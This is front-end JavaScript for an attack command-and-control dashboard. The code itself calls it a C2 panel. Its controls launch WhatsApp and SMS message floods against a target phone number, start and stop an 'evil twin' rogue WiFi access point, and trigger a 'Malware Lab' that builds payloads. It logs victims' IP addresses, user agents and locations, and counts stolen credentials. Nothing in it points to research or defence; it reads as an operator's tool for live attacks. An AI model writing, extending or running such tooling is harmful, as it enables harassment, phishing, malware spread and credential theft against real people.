const socket = io();
let currentPanel = 'overview';

// ============ PANEL SWITCHING ============
document.querySelectorAll('.nav-item').forEach(item => {
    item.addEventListener('click', (e) => {
        e.preventDefault();
        const panel = item.dataset.panel;
        switchPanel(panel);
    });
});

function switchPanel(panel) {
    document.querySelectorAll('.nav-item').forEach(i => i.classList.remove('active'));
    document.querySelector(`[data-panel="${panel}"]`)?.classList.add('active');
    document.querySelectorAll('.panel').forEach(p => p.classList.remove('active'));
    document.getElementById(`panel-${panel}`)?.classList.add('active');

    currentPanel = panel;
    const titles = { overview: '📊 System Overview', attacks: '⚔️ Attack Panel', victims: '🎯 Victims', 
                     malware: '🦠 Malware Lab', logs: '📋 Live Log', settings: '⚙️ Settings' };
    document.getElementById('panelTitle').textContent = titles[panel] || panel;
}

// ============ SOCKET HANDLERS ============
socket.on('connect', () => {
    document.getElementById('statusDot').className = 'status-dot online';
    document.getElementById('statusText').textContent = 'ONLINE';
    addLog('🟢 Connected to C2 server');
});

socket.on('disconnect', () => {
    document.getElementById('statusDot').className = 'status-dot offline';
    document.getElementById('statusText').textContent = 'OFFLINE';
    addLog('🔴 Disconnected from C2');
});

socket.on('fullState', (state) => {
    updateStats(state.stats);
    updateVictims(state.victims || []);
    updateActiveAttacks(state.activeAttacks || []);
    document.getElementById('wifiBtn').textContent = state.wifiActive ? '🛑 Stop Evil Twin' : '📡 Start Evil Twin';
});

socket.on('tick', (data) => {
    document.getElementById('cpuValue').textContent = (data.cpu || 0).toFixed(1) + '%';
    document.getElementById('cpuBar').style.width = Math.min(data.cpu * 10, 100) + '%';
    document.getElementById('uptimeBadge').textContent = 'Uptime: ' + (data.stats?.uptime || '0h');

    if (data.stats) updateStats(data.stats);
});

socket.on('newVictim', (victim) => {
    addLog(`🎣 Victim: ${victim.ip} — ${(victim.ua || '').substring(0, 30)}`);
    addVictimRow(victim);
});

socket.on('attackStart', (data) => {
    addLog(`⚔️ Attack: ${data.type} on ${data.number} (${data.count})`);
});

socket.on('attackDone', (data) => {
    addLog(`✅ Attack complete: ${data.result?.sent || 0} messages`);
});

socket.on('allStop', () => {
    addLog('🛑 All attacks terminated');
});

// ============ ATTACK FUNCTIONS ============
function launchAttack() {
    const type = document.getElementById('attackType').value;
    const number = document.getElementById('attackNumber').value;
    const count = parseInt(document.getElementById('attackCount').value);

    if (!number || !count) return alert('Fill all fields');

    fetch('/api/attack', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ type, number, count })
    }).then(r => r.json()).then(data => {
        addLog(`🚀 Launched ${type} on ${number} — Attack ID: ${data.attackId}`);
    });
}

function stopAll() {
    fetch('/api/stop', { method: 'POST' });
    addLog('🛑 Stopping all attacks...');
}

function toggleWifi() {
    fetch('/api/wifi/toggle', { method: 'POST' }).then(r => r.json()).then(data => {
        const btn = document.getElementById('wifiBtn');
        if (data.status === 'started') {
            btn.textContent = '🛑 Stop Evil Twin';
            btn.classList.add('active');
            addLog('📡 Evil twin WiFi started');
        } else {
            btn.textContent = '📡 Start Evil Twin';
            btn.classList.remove('active');
            addLog('📡 Evil twin WiFi stopped');
        }
    });
}

function buildMalware() {
    const type = document.getElementById('malwareType')?.value || 'all';
    fetch('/api/malware/build', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ type })
    }).then(r => r.json()).then(data => {
        addLog(`🦠 Malware built: ${data.payloads?.length || 0} payloads`);
        if (data.payloads) {
            const container = document.getElementById('malwareResults');
            if (container) {
                container.innerHTML = data.payloads.map(p => 
                    `<div class="malware-item">
                        <strong>${p.name}</strong>
                        <code>${p.filename}</code>
                        <span>SHA256: ${p.sha256?.substring(0,16)}...</span>
                    </div>`
                ).join('');
            }
        }
    });
}

// ============ UI UPDATES ============
function updateStats(stats) {
    if (!stats) return;
    document.getElementById('ovWhatsApp').textContent = stats.whatsappSent || 0;
    document.getElementById('ovSms').textContent = stats.smsSent || 0;
    document.getElementById('ovWifi').textContent = stats.wifiVictims || 0;
    document.getElementById('ovMalware').textContent = stats.malwareDeployed || 0;
    document.getElementById('ovCreds').textContent = stats.credentialsStolen || 0;
    document.getElementById('activeAttacksBadge').textContent = 'Active: ' + (stats.activeSessions || 0);
    document.getElementById('victimCountBadge').textContent = 'Victims: ' + (stats.wifiVictims || 0);
}

function addVictimRow(victim) {
    const tbody = document.getElementById('victimsTableBody');
    const row = document.createElement('tr');
    row.innerHTML = `
        <td>${new Date(victim.timestamp).toLocaleTimeString()}</td>
        <td><code>${victim.ip || 'N/A'}</code></td>
        <td>${(victim.ua || '').substring(0, 20)}</td>
        <td>${victim.geo || '??'}</td>
        <td>${victim.payload || '-'}</td>
        <td>${victim.data?.type || '-'}</td>
    `;
    tbody.insertBefore(row, tbody.firstChild);
    while (tbody.children.length > 200) tbody.removeChild(tbody.lastChild);
}

function updateActiveAttacks(attacks) {
    const container = document.getElementById('activeAttacksList');
    if (!attacks || attacks.length === 0) {
        container.innerHTML = '<p style="color:#555;">No active attacks</p>';
        return;
    }
    container.innerHTML = attacks.map(a => 
        `<div class="active-attack-item">
            <span>${a.type.toUpperCase()}</span>
            <span>🎯 ${a.target}</span>
            <span>${a.count} msgs</span>
            <span>⏱ ${a.elapsed}s</span>
        </div>`
    ).join('');
}

function updateVictims(victims) {
    const tbody = document.getElementById('victimsTableBody');
    if (tbody.children.length <= 1 || tbody.children[0]?.children[0]?.textContent === 'No victims recorded') {
        tbody.innerHTML = '';
        victims.slice(-50).reverse().forEach(v => addVictimRow(v));
    }
}

function addLog(message) {
    const container = document.getElementById('logContainer');
    const time = new Date().toLocaleTimeString();
    const entry = document.createElement('div');
    entry.className = 'log-entry';
    entry.innerHTML = `<span class="log-time">${time}</span> ${message}`;
    container.insertBefore(entry, container.firstChild);
    while (container.children.length > 200) container.removeChild(container.lastChild);
}

// ============ INITIAL LOAD ============
async function loadInitial() {
    try {
        const res = await fetch('/api/stats');
        const data = await res.json();
        updateStats(data.attacks);
        updateVictims(data.victims || []);
        updateActiveAttacks(data.activeAttacks || []);

        document.getElementById('siHostname').textContent = data.server?.hostname || '-';
        document.getElementById('siIp').textContent = data.server?.ip || '-';
        document.getElementById('siPlatform').textContent = data.server?.platform || '-';
        document.getElementById('siWhatsApp').textContent = data.whatsappReady ? '✅ Ready' : '⏳ Loading';
        document.getElementById('wifiBtn').textContent = data.wifiActive ? '🛑 Stop Evil Twin' : '📡 Start Evil Twin';

        document.getElementById('setChatId').textContent = data.server?.chatId || 'Configured';
        document.getElementById('setOwnerPhone').textContent = '+' + 'X'.repeat(10);
    } catch (e) {
        console.error('Load failed:', e);
    }
}

loadInitial();
setInterval(loadInitial, 15000);
